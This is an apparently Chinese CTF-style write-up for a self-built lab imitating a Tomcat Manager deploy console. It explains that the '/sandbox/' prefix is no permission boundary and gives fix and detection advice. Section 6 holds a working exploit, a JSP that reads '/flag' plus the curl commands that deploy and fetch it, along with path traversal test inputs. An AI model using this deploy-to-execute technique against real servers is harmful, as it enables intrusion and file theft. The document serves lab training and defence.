# WriteUp · 20 Anvil Ops 应用部署（Tomcat Manager 形态）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Anvil Ops 运维中台 · 应用部署台（自建；按 Tomcat Manager 9.0.120 真实页面形态实现，见 §9） |
| 栈 | Java 17 + Servlet 3.1 + Tomcat 9（`tomcat:9.0-jdk17-temurin`），部署由容器 HostConfig 的 autoDeploy 完成 |
| 容器端口 | 宿主 `127.0.0.1:18220` → 容器 `8080` |
| 镜像名 | `upload-labs-next/anvil-20:1` |
| flag 环境变量 | `PALA_FLAG` / `LAB_FLAG`，入口脚本写入 `/flag`，权限 444 |
| 演示账号 | `appops` / `Anvil@2026`（陈屿，应用运维）；另有一个只读账号不出现在题面 |
| 运行时目录 | 应用根目录 `$CATALINA_HOME/webapps`，停机目录 `/opt/anvil/stopped`，投放目录 `/opt/anvil/upload`，种子 `/opt/anvil/seed/intake` |
| 验收断言 | 81 项（`checks/solve.sh`，七段：六段验收 + 清理） |

## 2. 环境与启动

```bash
docker compose -f systems/anvil-ops/levels/20-app-deploy/docker/docker-compose.yaml build
LAB_PORT=18220 docker compose -f systems/anvil-ops/levels/20-app-deploy/docker/docker-compose.yaml up -d
LAB_PORT=18220 bash systems/anvil-ops/levels/20-app-deploy/checks/solve.sh
docker compose -f systems/anvil-ops/levels/20-app-deploy/docker/docker-compose.yaml down -v
```

构建阶段：编译共享外壳 `shell/java` 与本关 `src/src/deploy`，把 `src/web` 覆盖到 `webapps/ROOT`，并把 `shell/assets/manager.css` 复制到 `/manager/css/manager.css`；`conf/server.xml` 的 Host 加 `backgroundProcessorDelay="1"`，让发布/卸载在 1 秒内被容器扫描到。入口脚本每次启动重置沙箱：删掉上一轮的 `webapps/sandbox#*`，再用 `jar` 把 `/opt/anvil/seed/intake` 打成 `webapps/sandbox#intake.war`。

## 3. 业务链路

1. `/manager/html/login` 登录 → `/manager/html`：Message 区、Manager 链接（应用列表/部署说明/服务状态/退出）、应用表、发布区、容器信息。
2. 应用表按容器目录实时生成：`路径`、`版本`、`显示名`、`运行状态`、`会话`、`命令`（Stop/Start/Reload/Undeploy）；运行中行底色浅绿，根应用显示"受保护应用，本台不可操作"。
3. 发布区两种入口：上传 WAR（`deployWar`），或从共享投放目录按 Context Path + 版本 + WAR 路径登记。发布后把包放进应用根目录，容器在 1 秒内展开并出现在应用表。
4. 生命周期：停止 = 把 WAR 移到停机目录并删展开目录，路径立刻 404；启动 = 移回；重载 = 删展开目录让容器重新展开；卸载 = 删包与展开目录，路径消失（即回滚到仍在册的版本）。
5. 演示流程：`sandbox#intake.war` 是种子应用，页面是"入库回执"。

## 4. 相关源码

| 文件 | 行 | 说明 |
|---|---|---|
| `src/src/deploy/UploadServlet.java` | 41 | 文件名校验：只接受 `<名称>.war`，不含路径分隔符与 `..` |
| `src/src/deploy/UploadServlet.java` | 46–47 | 由文件名推导 context 路径，并要求落在 `/sandbox/` 下，否则 403 |
| `src/src/deploy/UploadServlet.java` | 55–57 | 把 WAR 写进 `webapps`，随后等待展开目录出现 |
| `src/src/deploy/Store.java` | 60–75 | `pathVersion`：`#` → `/`，`##` → 版本（与容器规则一致） |
| `src/src/deploy/Store.java` | 76–78 | `inSandbox`：路径必须是 `/sandbox/<非空>` |
| `src/src/deploy/Store.java` | 89–120 | 应用表：遍历 `webapps` 与停机目录，推导路径与版本 |
| `src/src/deploy/ActionServlet.java` | 42–70 | 停止/启动/重载/卸载，动作前再次核对沙箱范围 |
| `src/web/WEB-INF/web.xml` | 31–42 | 部署台路由；`EncodingFilter` 在 14 行，`Boot` 监听器在 18 行 |
| `docker/Dockerfile` | 12 | Host 扫描间隔 1 秒 |
| `docker/docker-entrypoint.sh` | 17–21 | 启动重置沙箱并用 `jar` 生成种子应用 |

## 5. 根因

部署台的核心动作是"把应用包放进应用根目录，由容器加载执行"。沙箱在这里是一个 **URL 命名空间**（`/sandbox/` 前缀），不是权限边界：

- 控制台只校验**发布路径**（第 46–47 行），不校验包内容，也不校验应用运行时的能力；
- 容器把 WAR 展开后由同一个 JVM 提供服务，应用代码继承 Tomcat 进程的身份与文件权限；
- 平台内部应用（根应用）虽然在本台只读，但它们与沙箱应用共用同一个进程与文件系统。

因此"能往沙箱发布一个包"等于"能在容器里执行自己的代码"，读 `/flag` 只是随之而来的结果。同一份代码里 `#`/`##` 的推导（`Store.pathVersion`）与容器实测行为一致，`#..` 会被文件名校验与容器分别拒绝，两条都不构成越界手段。

## 6. 复现步骤

### 6.1 正常业务

```bash
curl -sS -o /dev/null -w '%{http_code} %{redirect_url}\n' http://127.0.0.1:18220/manager/html
# 302 http://127.0.0.1:18220/manager/html/login

curl -sS -c cj -b cj -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  -d 'username=appops&password=Anvil@2026' http://127.0.0.1:18220/manager/html/login
# 302 http://127.0.0.1:18220/manager/html

curl -sS -b cj http://127.0.0.1:18220/manager/html | grep -o '/sandbox/intake' | head -1
# /sandbox/intake

curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18220/sandbox/intake/
# 200   （页面标题：入库回执 · 沙箱示例应用）
```

应用表实际内容（`路径` 列）：`/`、`/sandbox/intake`。

### 6.2 反例

```bash
# 未登录发布：401
curl -sS -o /dev/null -w '%{http_code}\n' -F 'deployWar=@/tmp/sandbox#receipt.war' \
  http://127.0.0.1:18220/manager/html/upload
# 401

# 发布到沙箱命名空间以外：403，应用不落地
curl -sS -b cj -o /tmp/wrong.html -w '%{http_code}\n' \
  -F 'deployWar=@/tmp/sandbox#receipt.war;filename=receipt.war' \
  http://127.0.0.1:18220/manager/html/upload
# 403   页面提示：仅允许发布到沙箱命名空间 /sandbox/ 下的应用。
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18220/receipt/
# 404

# 应用名里带上级目录：400
curl -sS -b cj -o /dev/null -w '%{http_code}\n' \
  -F 'deployWar=@/tmp/sandbox#receipt.war;filename=sandbox#..#escape.war' \
  http://127.0.0.1:18220/manager/html/upload
# 400

# 用版本号落到沙箱根部（推导路径是 /sandbox 而不是 /sandbox/…）：403
curl -sS -b cj -o /dev/null -w '%{http_code}\n' \
  -F 'deployWar=@/tmp/sandbox#receipt.war;filename=sandbox##version.war' \
  http://127.0.0.1:18220/manager/html/upload
# 403

# 非 WAR 包：400；根应用不可卸载：403；非法应用名：400
curl -sS -b cj -o /dev/null -w '%{http_code}\n' \
  -F 'deployWar=@/tmp/sandbox#receipt.war;filename=sandbox#receipt.zip' \
  http://127.0.0.1:18220/manager/html/upload
# 400
curl -sS -b cj -o /dev/null -w '%{http_code}\n' -d 'war=ROOT.war' \
  http://127.0.0.1:18220/manager/html/undeploy
# 403
curl -sS -b cj -o /dev/null -w '%{http_code}\n' -d 'war=../../etc/passwd' \
  http://127.0.0.1:18220/manager/html/stop
# 400

# 目标文件与 WEB-INF 都不在可直读位置
curl -sS -b cj -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18220/flag          # 404
curl -sS -b cj -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18220/WEB-INF/web.xml  # 404
```

### 6.3 预期利用

1. 按业务格式打一个 WAR，页面读取容器内的目标文件（`checks/solve.sh` 的 `build_war` 生成同样的包）：

```bash
mkdir -p /tmp/p20/WEB-INF
cat > /tmp/p20/index.jsp <<'JSP'
<%@ page contentType="text/html;charset=UTF-8" %><%@ page import="java.nio.file.*" %><%
  String v = new String(Files.readAllBytes(Paths.get("/flag")), "UTF-8").trim();
%><html><body>入库回执（沙箱实例）：<%= v %></body></html>
JSP
cat > /tmp/p20/WEB-INF/web.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<web-app xmlns="http://xmlns.jcp.org/xml/ns/javaee" version="3.1"/>
XML
python3 - /tmp/p20 '/tmp/sandbox#receipt.war' <<'PY'
import os, sys, zipfile
src, out = sys.argv[1], sys.argv[2]
with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
    for root, _, files in os.walk(src):
        for f in files:
            p = os.path.join(root, f)
            z.write(p, os.path.relpath(p, src))
PY
```

2. 以沙箱路径发布：文件名 `sandbox#receipt.war` 推导出 `/sandbox/receipt`。

```bash
curl -sS -b cj -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  -F 'deployWar=@/tmp/sandbox#receipt.war' http://127.0.0.1:18220/manager/html/upload
# 302 http://127.0.0.1:18220/manager/html
# 部署台消息：已发布 sandbox#receipt.war，容器展开完成，可在应用表中查看。
```

3. 访问刚发布的路径：

```bash
curl -sS http://127.0.0.1:18220/sandbox/receipt/index.jsp
```

实际输出：

```
<html><body>入库回执（沙箱实例）：<注入的 flag></body></html>
```

## 7. flag 获取与验证

```
<注入的 flag>
```

出现在发布后的沙箱应用页面（`GET /sandbox/receipt/index.jsp`）。`checks/solve.sh` 第 [2] 段断言页面包含 `$FLAG`，第 [6] 段重置后重新发布再取一次。

## 8. 修复建议

1. **沙箱不能只做路径前缀**：把"沙箱应用"放到独立进程/独立容器/独立用户下运行（例如每应用一个 Tomcat 实例或独立的只读 rootfs），不要与平台内部应用共用 JVM 与文件系统。
2. **发布内容审批**：WAR 入库前做静态检查与黑白名单（禁止可执行页面与自定义类加载），并对待发布包做签名校验；审批通过后再由独立部署器落地。
3. **最小权限运行**：Tomcat 以非 root 专用账号运行，目标文件不对该账号可读；应用根目录与应用运行目录分离。
4. **生命周期操作二次授权**：Stop/Undeploy 影响线上流量，要求二次确认与审计；本台的可操作集合按账号显式收窄，而不是只按路径判断。
5. **命名语义统一**：由控制台计算路径并显式传给容器（`Context` 配置），不要让文件名隐式决定路径；`#`/`##` 的推导必须在控制台与容器两侧使用同一实现。

## 9. 与真实来源的差异声明

- **不是 Tomcat Manager 本身**：本关是自建的部署台（`deploy.*` servlet），没有安装或改造 Apache 的 `manager` 应用，也没有 Basic 认证与 `manager-gui` 角色。
- 页面形态按**实测**的 Tomcat Manager 9.0.120 页面复刻：Tahoma/Arial、金色分区条 `#D2A41C`、表头 `#FFDC75`、运行行 `#C3F3C3`、`Path/Version/Display Name/Running/Sessions/Commands` 六列与 Stop/Start/Reload/Undeploy 表单、`Deploy` 与 `Server Information` 分区。原始 HTML、CSS、截图在 `docs/evidence/tomcat-manager.md` 与 `docs/evidence/assets/tomcat-manager/`。
- **命名语义是实测真实行为**（同一份证据文档第 5 节）：`foo#bar.war` → `/foo/bar`；`foo##bar.war` → `/foo` 的并行版本 `bar`；`foo2#..#bar.war` 被容器判为非法并忽略；`/foo` 与 `/foo/bar` 可并存，子 context 优先。本关的 `Store.pathVersion` 与之一致，并由第 [3] 段负对照覆盖。
- **沙箱授权规则是自建的**：真实 Tomcat 只有 `manager-gui`/`manager-script` 等角色，没有"沙箱命名空间"概念。本关为了让"部署即执行"的边界可讨论，加了 `/sandbox/` 前缀规则，它是业务规则，不是产品事实。
- **没有 CVE 锚点**：参考材料是 xz.aliyun.com 的报告 52（Tomcat 部署利用思路），本关不声称复现任何 CVE。容器的 autoDeploy 展开、`#`/`##` 命名、卸载后 context 消失都是产品默认行为。

## 10. 检测与防御视角

- 日志：`Catalina-utility` 线程在数秒内连续出现 `deployWAR`；`webapps` 下出现新的 `*.war` 且与发布审批记录不一致；`Deploy` 请求的来源账号平时不发布应用。
- 指标：应用数在短时间内增长、单账号连续发布、发布后立刻有外部访问命中新路径。
- 防御层次：进程隔离 → 内容审批 → 最小权限 → 审计与二次确认。只在控制台加路径校验（本关第 46 行那类检查）挡不住"发布即可执行"这个事实。
